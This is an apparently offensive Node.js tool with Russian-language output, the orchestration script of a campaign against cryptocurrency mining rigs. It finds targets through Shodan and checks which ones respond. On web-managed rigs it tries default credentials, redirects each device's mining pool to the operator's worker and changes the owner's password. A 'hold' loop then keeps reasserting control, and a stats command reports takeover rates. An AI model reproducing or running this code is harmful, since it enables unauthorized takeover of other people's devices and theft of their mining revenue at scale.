process.on('unhandledRejection', e => console.error('unhandled:', e && e.message || e));

const cfg = require('./config');
const store = require('./store');
const shodan = require('./shodan');
const webscan = require('./webscan');
const probe = require('./probe');
const auth = require('./auth');
const sw = require('./switch');

if (!cfg.poolUser) throw new Error('Нет POOL_USER (логин воркера)');

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

async function pool(items, n, fn) {
  const q = [...items];
  await Promise.all(Array.from({ length: n }, async () => { while (q.length) await fn(q.shift()); }));
}

async function scan() {
  if (cfg.shodanCookie) await webscan.scan();
  else await shodan.scan();
}

async function probeCmd() {
  const targets = store.uniqueTargets();
  const r = await probe.probeAll(targets);
  console.log(`проверка: ${r.done}, живых ${r.alive}`);
}

async function ownOne(t) {
  const worker = store.nextWorker(t.id);
  const user = cfg.workerName(worker);
  let cred = null;
  if (t.kind === 'web') {
    cred = await auth.login(`http://${t.ip}:${t.port}`);
    store.log({ ev: cred ? 'auth-ok' : 'auth-fail', id: t.id, user: cred && cred.user });
    console.log(`${t.id} ${t.model || '?'} auth ${cred ? cred.user + '/***' + (cred.user ? '' : '') : 'FAIL'}`);
    if (!cred) return;
    if (!t.model) {
      const c = cred.conf || '';
      if (/zec|equihash|z1[157]\b/i.test(c)) t.model = 'Z-series';
      else if (/dash|x11/i.test(c)) t.model = 'D-series';
      else if (/ltc|litecoin|scrypt/i.test(c)) t.model = 'L-series';
    }
  }
  const url = sw.pickPool(t.id, t.model);
  if (cfg.dryRun) {
    store.log({ ev: 'would-switch', id: t.id, url, user });
    console.log(`${t.id} dry: переключил бы на ${url} (${user})`);
    return;
  }
  const res = t.kind === 'web' ? await sw.setViaWeb(t, url, cred, user) : await sw.setViaApi(t, url, user);
  store.log({ ev: 'switch', id: t.id, url, user, ...res });
  if (res.ok) {
    if (t.kind === 'web') {
      const np = await sw.changePassword(t, cred);
      store.log({ ev: np ? 'pass-changed' : 'pass-kept', id: t.id });
      if (np) console.log(`${t.id} web-пароль сменён`);
    }
    store.addOwned({ id: t.id, ip: t.ip, port: t.port, kind: t.kind, model: t.model, url, worker, user, cred });
    console.log(`${t.id} OK -> ${url} (${user})`);
  } else {
    console.log(`${t.id} FAIL ${res.error || res.reply || res.httpStatus || ''}`);
  }
}

async function own() {
  const state = new Map();
  try {
    for (const l of require('fs').readFileSync(require('path').join(cfg.dataDir, 'log.jsonl'), 'utf8').split('\n').filter(Boolean)) {
      const r = JSON.parse(l);
      if (r.ev === 'alive' || r.ev === 'dead') state.set(r.id, r.ev);
    }
  } catch (_) {}
  const targets = store.uniqueTargets().filter(t => state.get(t.id) === 'alive');
  console.log(`доступ: целей ${targets.length}, dry ${cfg.dryRun}`);
  const q = [...targets];
  let done = 0;
  await pool(q, Math.max(4, Math.floor(cfg.concurrency / 2)), async (t) => {
    if (store.owned().some(o => o.id === t.id)) return;
    await ownOne(t);
    done++;
    if (done % 5 === 0) await sleep(100);
  });
}

async function holdOne(o) {
  const t = { id: o.id, ip: o.ip, port: o.port, kind: o.kind };
  const worker = o.worker || store.nextWorker(o.id);
  const user = o.user || cfg.workerName(worker);
  const active = await sw.isActive(t, o.url, o.cred, user);
  if (active === true) return;
  if (active === null) { store.log({ ev: 'hold-unreachable', id: o.id }); return; }
  store.log({ ev: 'hold-restore', id: o.id, url: o.url });
  console.log(`${o.id} вернули на ${o.url}`);
  if (cfg.dryRun) return;
  const res = o.kind === 'web' ? await sw.setViaWeb(t, o.url, o.cred, user) : await sw.setViaApi(t, o.url, user);
  store.log({ ev: 'hold-switch', id: o.id, ...res });
}

async function hold() {
  const list = store.owned();
  console.log(`удержание: целей ${list.length}`);
  const q = [...list];
  await pool(q, Math.max(4, Math.floor(cfg.concurrency / 2)), holdOne);
  console.log('удержание: цикл завершён');
}

async function holdLoop() {
  for (;;) {
    try { await hold(); } catch (e) { console.error('hold:', e.message); }
    console.log(`пауза ${cfg.holdMinutes} мин`);
    await sleep(cfg.holdMinutes * 60000);
  }
}

function stats() {
  const targets = store.uniqueTargets();
  const lines = (() => {
    try { return require('fs').readFileSync(require('path').join(cfg.dataDir, 'log.jsonl'), 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)); } catch (_) { return []; }
  })();
  const first = (ev) => new Set(lines.filter(l => l.ev === ev).map(l => l.id));
  const state = new Map();
  for (const l of lines) if (l.ev === 'alive' || l.ev === 'dead') state.set(l.id, l.ev);
  const alive = new Set([...state].filter(([, v]) => v === 'alive').map(([k]) => k));
  const authOk = first('auth-ok');
  const owned = new Map(store.owned().map(o => [o.id, o]));
  const byModel = {};
  for (const l of lines) if (l.ev === 'alive' && l.model) byModel[l.model] = (byModel[l.model] || 0) + 1;
  const reachable = [...owned.values()].filter(o => {
    const last = [...lines].reverse().find(l => l.id === o.id && l.ev.startsWith('hold-'));
    return !last || last.ev !== 'hold-unreachable';
  }).length;
  console.log('--- статистика ---');
  console.log(`целей в базе: ${targets.length}`);
  console.log(`отвечают (живые): ${alive.size}`);
  console.log(`дефолтные креды подошли: ${authOk.size}`);
  console.log(`переключено (всего): ${owned.size}, из них доступны сейчас: ${reachable}`);
  const models = Object.entries(byModel).sort((a, b) => b[1] - a[1]).slice(0, 10);
  if (models.length) console.log('модели:', models.map(([m, n]) => `${m}×${n}`).join(', '));
  const rate = targets.length ? (owned.size / targets.length * 100).toFixed(1) : '0';
  console.log(`доля переключённых от базы: ${rate}%`);
}

async function all() {
  await scan();
  await probeCmd();
  await own();
  stats();
}

const cmd = process.argv[2] || 'help';
const map = { scan, probe: probeCmd, own, hold, holdloop: holdLoop, stats, all };
if (map[cmd]) Promise.resolve(map[cmd]()).catch(e => { console.error(e.message); process.exit(1); });
else console.log('команды: scan | probe | own | hold | holdloop | stats | all   (env: DRY_RUN=1)');
